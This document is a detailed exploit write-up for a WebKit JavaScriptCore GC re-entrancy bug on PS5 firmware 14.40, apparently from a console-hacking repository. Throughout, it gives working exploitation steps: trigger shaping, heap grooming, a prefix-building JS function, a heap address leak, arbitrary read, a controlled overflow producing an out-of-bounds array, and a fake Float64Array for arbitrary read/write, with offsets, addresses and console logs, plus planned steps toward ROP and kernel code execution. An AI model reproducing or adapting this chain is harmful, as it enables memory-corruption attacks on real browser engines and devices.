# 14.40 beyond the 48-bit deref: stable trigger, heap leak, arbitrary read, byte-exact overflow

**Status:** everything below was run on a retail PS5, firmware `26.08-14.40.00`,
WebKit `616.1.27.211.1`, JIT/DFG/FTL off, through the User's Guide WebView
(the same setup as p992/p994 in this repo).

**Contact:** if you want to work on this together, message me on Discord:
**`herrheise`**

> This is a follow-up to GUIDE.md / Bug 2 (`ErrorInstance::computeErrorInfo`
> GC re-entrancy, WebKit bug 267785). The 48-bit deref is the start, not the
> end: by changing the *shape* of the trigger the same bug gives
> (1) a **heap pointer leak** (the "missing address"), (2) a repeatable
> **arbitrary read** (16 bytes per HIT, any mapped address) and (3) a
> byte-exact **overflow write**. With that we get an out-of-bounds array
> (`length = 0x57575757`) on 14.40.

---

## TL;DR

| Primitive | How | Console evidence |
|---|---|---|
| Stable, non-fatal trigger | 2-frame loop (`Error.stackTraceLimit = 2`), fresh rope per iteration, `scrub(64)`, jitter, 2-groom-rounds + anchor | HITs repeat for thousands of iterations without dying |
| **Heap pointer leak** | prefix `len = 0` → the confused frame name ends with 16 bytes of *uninitialised* tail of a recycled 49-page block; groom fills those with object pointers → bytes `4..11` = `P = 0x00000010_00xxxxxx` | `P929-HIT1 w16=10000000404187001000000040418700` → `LEAKPTR 0x1000874140` |
| **Arbitrary read** (16 B / HIT) | prefix `len = 16`, `ptr = P` → the confused frame name *starts* with 16 bytes copied from `P`; read them from `error.stack` at `nameStart = lastIndexOf('@') - N` | `P929-READ-HEX 80bc0000001800000000000000000000` at `0x1000874140` |
| **Byte-exact overflow write** | prefix `len = 16 + DELTA`, `ptr = valid addr` → DELTA bytes past the end of the flattened rope buffer; fiber content = payload (`TextDecoder('latin1')` → arbitrary bytes) | `P936-TAILCHECK rel=4172 hex=45464748494a4b4c4d4e4f5051525354` |
| **OOB array** | overflow `delta = 4188` lands on the neighbour slice-array's `IndexingHeader` → `publicLength = vectorLength = 0x57575757` | `P939-ARRAY-HIT idx=140 len=1465341783 hex=0x57575757` |
| **Arbitrary R/W** | repair the neighbour's `PreciseAllocation` header in the same overflow (template read before arming, masked), then fake `Float64Array` in a KEEP block + raw JSValue injection -> `m_vector` retarget | `P1000-ARWREAD true`, `ARWWRITE true`, `ARWRETARGET true`, `ARWW2 true true` |

Probes in this repo: **`p998.html`** (leak + arbitrary read), **`p999.html`**
(overflow → OOB array), **`p1000.html`** (full chain: repaired overflow → OOB →
fake `Float64Array` → arbitrary read/write). They use the same `/beacon/P...`
convention as the existing probes.

---

## 1. Why p992 dies, and how to get a repeatable HIT instead

p992 uses 100 nested IIFEs with ~1 MB `displayName`s and reads `error.stack`
once. The GC lands somewhere in the middle of the 100-frame materialisation
and the process dies (secondary UAF of the `Vector<StackFrame>`). That is a
crash oracle, not a primitive.

The stable shape is the opposite: **short stack, fresh rope every iteration,
GC deliberately parked on the last frame**:

- `Error.stackTraceLimit = 2`. Two frames are captured at `new Error()`:
  - frame 0: an inner function immediately called, with a *flat* 64-char
    `displayName` (`'F'.repeat(64)`). Its callee is dead when `.stack` is
    read, so the GC finalizer sees an unmarked frame and enters
    `computeErrorInfo` again (the bug).
  - frame 1: the `outer` function. Its `displayName` is a **fresh rope**
    `prefix + fiber`, where `fiber` is a freshly allocated ~196 KB string
    (`'E'.repeat(N-16)` or a `TextDecoder` result) and `prefix` is a
    16-char string we control (see §3).
- After `err = outer()`: `scrub(64, 1)` (a small recursive call) wipes the
  stale stack slots so the inner callee is really unmarked, then a jitter
  allocation `'j'.repeat(r)` with `r = (iter * 2654435761) % 393216` breaks
  the GC phase trap (without jitter the GC always lands on the fiber step
  → no HIT).
- Every iteration creates a **new** `outer` closure via `new Function(...)()`
  so the rope and the fiber are fresh; a shared fiber never hits.
- `err.stack` is read every iteration in a `try/catch`.

With `Error.stackTraceLimit = 2` the GC lands on the last captured frame and
the process **survives**: `computeErrorInfo` is re-entered for the same
`ErrorInstance` while it is materialising the stack string, the rope cell is
converted to a flat string by the inner pass, and the outer pass keeps
resolving the same cell — the confusion described in §3.

### Groom (needed for the leak)

Before the loop:

- 2 rounds × 220 arrays `src.slice(0, 25000)` (`src = new Array(25000).fill(marker)`).
  A `slice` with count 25000 allocates an exact 25000-slot butterfly:
  200008 bytes → rounded to **49 pages = 0x31000** in bmalloc/libpas.
  The arrays are dropped (`keep = null`) so their 49-page butterflies are
  recycled by the rope buffers.
- each round: 24 churn waves of 20000 small objects `{a:j, b:marker}` to push
  the GC, then `window.__ANCHOR = 'A'.repeat(98304)`.

`N = 196608`: the rope length. The flat `StringImpl` allocated by
`JSRopeString::resolveRopeWithFunction` is `20 + N = 196628` bytes → also
**49 pages**. The fiber is `N - 16 = 196592` chars, prefix is 16 chars.

Parameters that worked: `maxiter=4000`, `jitter=393216`, `scrub=64`,
`anchor=98304`, `g=220`, `al=25000`, `waves=24`, `rounds=2`.

HITs happen roughly every 20–200 iterations (jitter dependent). If the leak
returns `0x4545…` or `0x6a6a…` or `0x0` (`BAD-P`), just click again — the
tail of the first recycled block is state dependent.

---

## 2. What the confusion actually does (14.40 source)

This is the part that makes the primitive controllable. Verified against the
14.40 JSC source (`JSString.cpp`, `JSStringInlines.h`, `StringView.h`,
`StringImpl.h`):

1. Outer `JSRopeString::resolveRopeWithFunction` allocates the flat buffer
   `X = StringImpl::tryCreateUninitialized(N)` (49-page block, data at
   `X + 20`), then calls `vm.heap.reportExtraMemoryAllocated(...)`.
2. That triggers a GC **inside** the outer resolve. During finalization the
   same `ErrorInstance` is finalized → re-entrant `computeErrorInfo` →
   `getCalculatedDisplayName` → `displayName->tryGetValue()` → inner
   `resolveRope` on the **same rope**: allocates its own flat `Y`, resolves
   the fibers, and `convertToNonRope(Y)` overwrites the rope cell's
   `m_fiber` with `Y`.
3. Back in the outer resolve: `resolveRopeInternalNoSubstring` reads the
   rope cell *again*:
   - `fiber0()` = `Y` (a `StringImpl*` read as a `JSString*`),
   - `fiber1()` = the real fiber string (the compact fiber fields are not
     cleared by `convertToNonRope`),
   - `length()` = `N`.
4. `resolveToBuffer(fiber0 = fake JSString @ Y, fiber1 = fiber, ...)`:
   `fiber0->isRope()` reads `*(Y + 8)` = `Y.m_data8` = `Y + 20` (aligned),
   so it is "not a rope". Then `fiber0->valueInternal().impl()` is
   `*(StringImpl**)(Y + 8) = Y + 20` — **the content of `Y` is interpreted
   as a `StringImpl`**.
5. Content of `Y` is `prefix (16 bytes) || fiber` (the inner resolve was not
   confused). So the fake `StringImpl` is:

   | offset in content | field | value |
   |---|---|---|
   | `0..3` | `m_refCount` | `u32le(1)` (unused) |
   | `4..7` | `m_length` | **`L` — our `len`** |
   | `8..15` | `m_data8` | **`ptr` — our target address** |
   | `16..19` | `m_hashAndFlags` | **first 4 fiber chars** |
   | `20..` | (real content start) | = fiber[4..] etc. |

6. `StringView view0 = fake impl`:
   - `is8Bit()` = `m_hashAndFlags & (1 << 2)` — i.e. **bit 2 of the first
     fiber byte**. `'E' = 0x45` and `'W' = 0x57` have it; `'A' = 0x41` and
     `0x00` do not (→ 16-bit path → garbage, silent failure).
   - `characters8()` = `m_data8 = ptr`, `length()` = `L`.
7. Two-fiber path in `resolveToBuffer`:
   - `view0.getCharacters(buffer)` → copies **`L` bytes from `ptr`** into
     `buffer[0 .. L)`;
   - `view1.getCharacters(buffer + view0.length())` → copies the real fiber
     (`N - 16` bytes) to `buffer + L` — **not** to `buffer + 16`.
8. The resulting stack frame name (length `N`, stored in the `error.stack`
   string) is therefore:

   ```
   buffer[0 .. N) = mem[ptr .. ptr + L)  ||  fiber[0 .. N - L)
   ```

   with the write going up to `buffer + L + (N - 16)`.

That single formula gives leak, read and write:

- `L = 0` → name = `fiber || 16 uninitialised tail bytes` (leak, §4),
- `L = 16` → name starts with 16 bytes from `ptr` (arbitrary read, §5),
- `L = 16 + DELTA` → `L + (N - 16) = N + DELTA` bytes written into an
  `N`-byte buffer → DELTA bytes overflow past the end (write, §6).

Reading the confused name out of `.stack`: the stack line is
`<name>@<url>:<line>:<col>`, so `lastAt = s.lastIndexOf('@')` (the URL has
no `@`), `nameStart = lastAt - N`, `s.slice(nameStart, nameStart + 16)` is
the first 16 bytes of `buffer` and `s.slice(lastAt - 16, lastAt)` is the
tail window.

In `error.stack` the **whole stack string** is `builder.toString()`, so
character indices in `s` are exact (`nameStart` works because the name is
`N` chars and the following `@` is the last `@`).

---

## 3. The 16-byte prefix (`mkPrefix`)

```js
function mkPrefix(len, ptrBig) {
  return String.fromCharCode.apply(null,
    [1,0,0,0,                          // m_refCount
     len & 255, (len>>>8)&255, (len>>>16)&255, (len>>>24)&255,  // m_length
     ...u64leBig(ptrBig)]);            // m_data8
}
```

Called once per phase and stored in `window.__PREFIX` so the `displayName`
expression in the compiled `outer` function is
`window.__PREFIX + fiber` (a rope; see §2).

`fiber` must be an 8-bit string whose first byte has bit 2 set. Both
`'E'.repeat(N-16)` and `'W'.repeat(N-16)` are fine. For arbitrary bytes use
`new TextDecoder('latin1').decode(u8)` with `u8[0] & 4` set and all bytes
≤ 0xFF (bytes `0x80..0x9F` are windows-1252 and up-convert to 16-bit).

---

## 4. Heap pointer leak (no address needed)

Phase 1: `prefix = mkPrefix(0, 0n)` → `L = 0`, so `view0` copies nothing and
the confused name is `fiber || 16 uninitialised bytes` — the last 16 bytes of
the freshly allocated 49-page `X` buffer (allocator doesn't zero memory).
With the groom (§1) those blocks were previously butterflies of arrays
filled with `marker` pointers, so the tail is:

```
[hi32(P)] [P (8 bytes, LE)] [lo32(P)]
```

and `P = leHexToBig(hex(s.slice(lastAt-16, lastAt)).slice(8, 24))` =
`0x00000010_00xxxxxx`, a JSC heap pointer (the `marker` JSFinalObject cell).

Console (2026-12-21, 07:50:46):

```
P929-HIT1 iter=92 len=196675 lastAt=196674
       w16=10000000404187001000000040418700
P929-LEAKPTR 0x1000874140
```

So 14.40's JSC heap lives at `0x1000_0000_0000 +` with actual cells in the
`0x10007…`–`0x1006…` ranges (see §7), which is why the hard-coded Kraken
chunk guesses (`0x1001b00000`, …) all missed: the heap is mapped sparsely,
you want the leak, not a guess.

---

## 5. Arbitrary read: 16 bytes per HIT

Phase 2: `prefix = mkPrefix(16, P)` (`L = 16`, `ptr = P`). On the next HIT
the confused name is `mem[P .. P+16) || fiber`; read it back:

```js
var lastAt = s.lastIndexOf('@'), nameStart = lastAt - N;
var val = hex(s.slice(nameStart, nameStart + 16));   // 16 bytes at P
```

Console (same run, 07:50:47, `P = 0x1000874140`):

```
P929-PHASE2 prefix=01000000100000004041870010000000
P929-HIT2 iter=148 len=196675 lastAt=196674 nameStart=66
P929-READ-HEX 80bc0000001800000000000000000000
```

(`80bc0000` = structureID 0xbc80 of the marker `JSFinalObject`, rest zero —
matches p930's `P+0` read.)

Notes:

- `setTarget(addr)` = `window.__PREFIX = mkPrefix(16, addr)`. Keep looping
  the same 2-frame loop; target changes take effect on the next HIT. A
  queue of targets gives multiple 16-byte reads per page load (p930 did 7
  reads, p932/933 a full pointer chase: JSArray cell → butterfly → slot0 →
  JSFunction cell → property slot → JSString → `m_fiber` → `StringImpl` →
  data pointer).
- Layout facts used for chasing (all console verified):
  JSArray: `+0` structureID/flags, `+8` `m_butterfly`.
  JSFunction: `+0` header, `+8` butterfly, property slot at `butterfly-16`.
  JSString: `+0` header, `+8` `m_fiber` (StringImpl*).
  `StringImpl`: `+0` refCount, `+4` length, `+8` `m_data8`, `+16` flags,
  data at `+20`.
  JSValue64: Int32 = `0xfffe000000000001`, cells = raw pointer, doubles =
  bits + `2^49`, double-array butterflies = raw doubles.
- HITs are probabilistic; a run keeps the loop alive after each HIT until
  `maxiter`. `BAD-P` (tail = `45…`/`6a…`/`0…`) just means the first HIT
  chose a non-pointer block — click again.

---

## 6. Byte-exact overflow write and the OOB array

Set `prefix = mkPrefix(16 + DELTA, validPtr)` (`L = 16 + DELTA`). Then from
§2 step 7/8:

- `view0` copies `L` bytes from `ptr` into `buffer[0 .. L)`;
- `view1` copies the `N - 16` fiber bytes to `buffer + L`;
- total written = `L + N - 16 = N + DELTA` bytes into the `N`-byte buffer
  of the flat `StringImpl` (allocation = 49 pages = 200704 bytes, `20 + N =
  196628`, so **slack = 4076 bytes**; the next 49-page block starts at
  `X + 0x31000`).

So exactly `DELTA` bytes land at `[X+20+N, X+20+N+DELTA)`:
`DELTA - 4076` bytes into the next block. Content = the last `DELTA` bytes
of the fiber (`fiber[N-16-DELTA .. N-16)`), i.e. fully controlled with a
`TextDecoder` fiber.

Console checks:

- `delta = 13000 / 40000 / 70000` (W fiber): W's up to rel 12288 / 39900 /
  66000, `rel = 70000` still mapped old content (E) → **exactly** `DELTA`
  bytes written, no crash.
- `delta = 4188` (`L = 4204`): writes slack + `112` bytes at the next block
  (`0x00..0x6F`). With a kept slice-array butterfly there, `0x68..0x6F` is
  its `IndexingHeader` (`publicLength` u32, `vectorLength` u32) and
  `butterfly` is `block + 0x70`:

```
P939-HIT1 iter=18 w16=1000000060c17a001000000060c17a00 p=0x10007ac160
P939-KEEP n=200 al=25000
P939-FREED n=100 kept=100
P939-ARMED len=4204 delta=4188 ptr=P fiber=W
P939-ARRAY-HIT idx=140 len=1465341783 hex=0x57575757
P939-KEEPSCAN hit#1 iter=50 hits=1
P939-DONE p939-array-hit
```

The `0x57575757` is the last 8 fiber chars `'WWWWWWWW'`; the array now has
`publicLength = vectorLength = 0x57575757` — an OOB array. `p999.html`
reproduces exactly this.

Feng-shui that made the neighbour land there (p939; `p999`):

1. allocate 200 kept arrays `src.slice(0, 25000)` **before** the groom
   (`src = new Array(25000).fill({k:1})`), then anchor + 2 groom rounds;
2. loop with `makeOuterE`; on `HIT1` validate `P` and free every second kept
   array (`keep[1]=keep[3]=…=null`; block pattern `[keep][free][keep][free]…`,
   so every freed 49-page block is followed by a kept block at `+0x31000`);
3. arm `makeOuterW` + `mkPrefix(16+4188, P)`; at each HIT scan the kept
   arrays for `length !== 25000`.

Pitfalls: (a) allocate the kept arrays **before** the groom — after the
groom the free pool is no longer pointer-filled and `HIT1` returns
`0x4545…`/`0x6a…`/`0x0`; (b) `delta = 4084` only reaches the 8 bytes before
the IndexingHeader (`block+0x00..0x07`, unused) — `4188` is the right value;
(c) free the arrays **after** `HIT1`, not before.

The `TextDecoder` / split-header variant (p944 in our log) writes
`publicLength = 25000 (0x61A8)`, `vectorLength = 0x57575757` by putting
`a8 61 00 00 57 57 57 57` in the last 8 fiber bytes; it is detected with
`arr[25000] !== undefined` (slow path reads up to `vectorLength`).

---

## 7. Heap layout observations on 14.40

- JSC heap window `0x1000_0000_0000 +`: object cells at `0x10007ac160`,
  `0x1000824160`, `0x1000874140`, `0x10008a0170`, `0x10008b0188`,
  `0x1000b84188`, `0x1004938188`, `0x10067e4188`; `StringImpl` (196 KB)
  blocks at `0x1002d80000`, `0x1002e5e000`, `0x1002ed6000`, `0x1002f07000`;
  `ArrayWithDouble` slice butterflies at `0x100029a070`, `0x100039a070`.
  So 14.40 uses a much wider range than the 14.00/14.10 Kraken window
  (`0x1000000000–0x1003000000`): cells & butterflies were seen up to
  `0x10067e…`, large `StringImpl` blocks around `0x1002d…`–`0x1003…`.
- 49-page block (0x31000) layout:
  - `StringImpl`: header at block `+0` (refCount u32, length u32,
    `data8 = block+0x14`, flags at `+0x10`, 8-bit = `0x0c` normally).
  - slice-array butterfly: `IndexingHeader` at block `+0x68`
    (`publicLength` u32, `vectorLength` u32), `butterfly` (slot 0) at
    `block + 0x70`; block stride `0x31000`.
  - allocation is not monotone for butterflies: consecutive kept slices can
    jump to another region (`0x100039a…` → `0x1000900…`), so don't assume a
    fixed stride across arbitrary indices.
- The rope flatten `newImpl` of a HIT is a 49-page `StringImpl` as well;
  its data is at `impl + 20`; `impl` is 4 KB aligned.
- `ArrayWithDouble` (indexingType byte `0x07` in the cell header,
  `ArrayWithContiguous = 0x09`, `ArrayWithInt32 = 0x05`) has raw doubles in
  the butterfly; `JSObject::visitChildren` skips double arrays (`visitElements`
  only scans contiguous/array-storage), LLInt `op_get_by_val` checks only
  `publicLength` for double/contiguous shapes.

---

## 8. From OOB array to arbitrary read/write (solved - p1000)

Continuing past ARRAY-HIT used to crash ~1-2 s later (at the first Full GC).
Root cause, from the source (heap/PreciseAllocation.h/.cpp,
heap/MarkedSpace.cpp, heap/WeakSet.cpp):

- Large butterflies (25000 slots) are PreciseAllocations, not MarkedBlock
  cells: block+0x00..0x67 is the PreciseAllocation header
  (m_next/m_prev, m_indexInSpace, m_cellSize = 0x30d50, flags / m_isMarked,
  m_attributes, m_lowerTierIndex = 0xff, m_subspace, WeakSet with m_vm),
  cell = block+0x68 (= IndexingHeader), butterfly = block+0x70. (That is why
  bf - block = 0x70, and why block+0x68 is the IndexingHeader we hit with
  delta = 4188.)
- The overflow writes block+0x00..0x6F of the neighbour - i.e. the whole
  PreciseAllocation header AND the IndexingHeader. At the next Full GC
  sweepPreciseAllocations() -> PreciseAllocation::sweep() ->
  WeakSet::sweep() walks the overwritten m_blocks pointers (0x4545...) and
  dies. Eden GCs do not sweep old precise allocations (nursery offset),
  which is why a churn of 10 rounds survived and the process died before 20.

Fix: carry the original 104-byte header through the overflow.

1. Before arming, read the first KEEP array's butterfly (R2..R4:
   P -> B -> cellK -> bfK) and read 7 x 16 bytes at bfK - 0x70 = the
   104-byte PreciseAllocation header + 8-byte IndexingHeader
   (0x30d50, m_subspace, m_vm, 0x61a8/0x61a8).
2. Mask the template: keep only 0x10..0x1F (cellSize, flags/m_isMarked,
   attributes, lowerTierIndex), zero 0x00..0x0F (list node) and 0x20..0x67
   (m_subspace/WeakSet). Two reasons: GC only needs the kept fields for a
   live marked allocation, and it guarantees no payload byte lies in
   0x80..0x9F - TextDecoder('latin1') is windows-1252, those bytes become
   U+2019/... (> 0xFF), turn the decoded fiber into a 16-bit string and
   silently break the 8-bit confusion (seen live: m_prev = 0x...92... ->
   153 HITs, hits=0; without the template header the overflow writes 0x45s
   -> len=0x45454545 and crashes).
3. Put the 104 masked bytes at fiber [196480..196583] (overflow rel
   4076..4179 = block+0x00..0x67) and 0x57 x 8 at [196584..196591]
   (rel 4180..4187 = IndexingHeader) - then ARRAY-HIT works at the first
   armed HIT and churn 40 -> GCOK: Full GC passes with the repaired header
   (verified in p951 and p1000).

With the crash gone the rest is standard JSC:

4. After ARRAY-HIT: create MK = {m:1} and 80 contiguous arrays
   C[i] = srcC.slice(0, 25000) (srcC filled with MK) - each is a 49-page
   ArrayWithContiguous PreciseAllocation (bf = block+0x70). Addrof MK via
   victim[0] = MK; read B -> cellM (1 HIT).
5. Scan the lattice above bfOOB (OOB[k*0x6200], k = 1..199-hitIdx, inside
   the mapped KEEP range) for cellM bits (slots 0 and 100), and verify by
   writing OOB[ix+7] = bits(P) and checking C[i][7] === victim (the scan
   also matches the source array srcC - test candidates until a C slice
   answers, as in p1000).
6. Read a real Float64Array(4) cell (48 bytes) for the fake layout:
   +0 header (structureID, m_type = 0x2f, flags 0x08), +8 butterfly 0,
   +16 m_vector (raw pointer - Gigacage is off), +24 m_length = 4,
   +32 m_byteOffset = 0, +40 m_mode = 0x10 (FastTypedArray).
7. Pick a KEEP double block above bfOOB (slots all 1.1), build the fake
   cell in slot 100 (OOB raw writes: hdr copy, 0, m_vector = B,
   m_length = 0x100000, 0, 0x10), write OOB[idxC+7] = bits(fakeAddr) and
   read F = C[i][7].
8. Inside one synchronous stretch (no BigInt / no GC; restore the C slot
   and null F afterwards): F[0] === bits(cellM) (raw read at B),
   F[0] = bits(P) -> victim[0] === victim (raw write at B),
   OOB[fakeIdx+2] = bits(bfOOB) -> F[0] === 1.1 (retarget m_vector),
   F[0] = bits(0x1122334455667788) -> readback + OOB[0] changed. All true
   on the console (p1000, 09:33):

P1000-FOUND k=3 bfC=0x10023a6070 idxC=75264 cidx=50
P1000-RAWJS cidx=50 C[ci][7]===victim? true
P1000-TA3 +32=... w0=0x82f000000b190 mlen=0x4 mode=0x10
P1000-FAKEPOS keepK=2 keepBf=0x1002375070 fakeIdx=50276 fakeAddr=0x1002375390
P1000-ARWREAD F[0]==bits(cellM)? true
P1000-ARWWRITE F[0]=bits(P) -> victim[0]===victim? true
P1000-ARWRETARGET m_vector=bfOOB -> F[0]===1.1? true
P1000-ARWRAW persist? true
P1000-ARWW2 F[0]=bits(0x1122..) readback? true OOB[0] changed? true
P1000-CHURN c=10
P1000-GCOK survived churn=10

Arbitrary read/write recipe: set the m_vector word of the fake cell
(OOB[fakeIdx+2] = bits(target)) -> F[0..n] reads/writes raw 64-bit doubles
at target (m_length = 0x100000 gives an 8 MB window; re-point for other
addresses). No GC while the fake pointer sits in the C slot.

Still open: native code execution in WebContent (find the JSC/WebKit binary
base + gadgets via ARW, fake JSFunction/NativeExecutable or a CFI-valid
callback -> ROP syscall chain) and then the kernel path (14.40 calibration).

## 9. Probes in this PR

| Probe | What it does | Expect |
|---|---|---|
| `document/en/ps5/probes/p998.html` | stable 2-frame loop; phase 1 leak, phase 2 read 16 bytes at the leaked pointer | `HIT1 … w16=…` → `LEAKPTR 0x1000…` → `PHASE2` → `HIT2` → `READ-HEX …` → `DONE` (page stays alive). On `BAD-P` click again |
| `document/en/ps5/probes/p999.html` | 200 kept slice arrays + W-fiber overflow `delta=4188` → IndexingHeader → OOB array | `HIT1` → `FREED` → `ARMED` → `ARRAY-HIT idx=… len=1465341783 hex=0x57575757` → `DONE` (page alive). On `BAD-P` click again |
| `document/en/ps5/probes/p1000.html` | full chain: header-repaired overflow -> OOB -> 80 C slices -> fake `Float64Array` -> ARW tests + churn | `... ARRAY-HIT len=0x57575757` -> `FOUND ... cidx=...` -> `ARWREAD true` -> `ARWWRITE true` -> `ARWRETARGET true` -> `ARWW2 true true` -> `GCOK` -> `DONE`. On `BAD-P`/`NOFOUND`/`NOKEEP` click again |

Both are self-contained (same `/beacon/P…` convention as p992/p994/p997),
no dependencies on our host.

---

*Console beacon excerpts above are from the 2026-12-21 session on a retail
PS5 14.40 through the User's Guide WebView (host `10.10.10.234`, beacons
`P929`, `P936`, `P939`).*
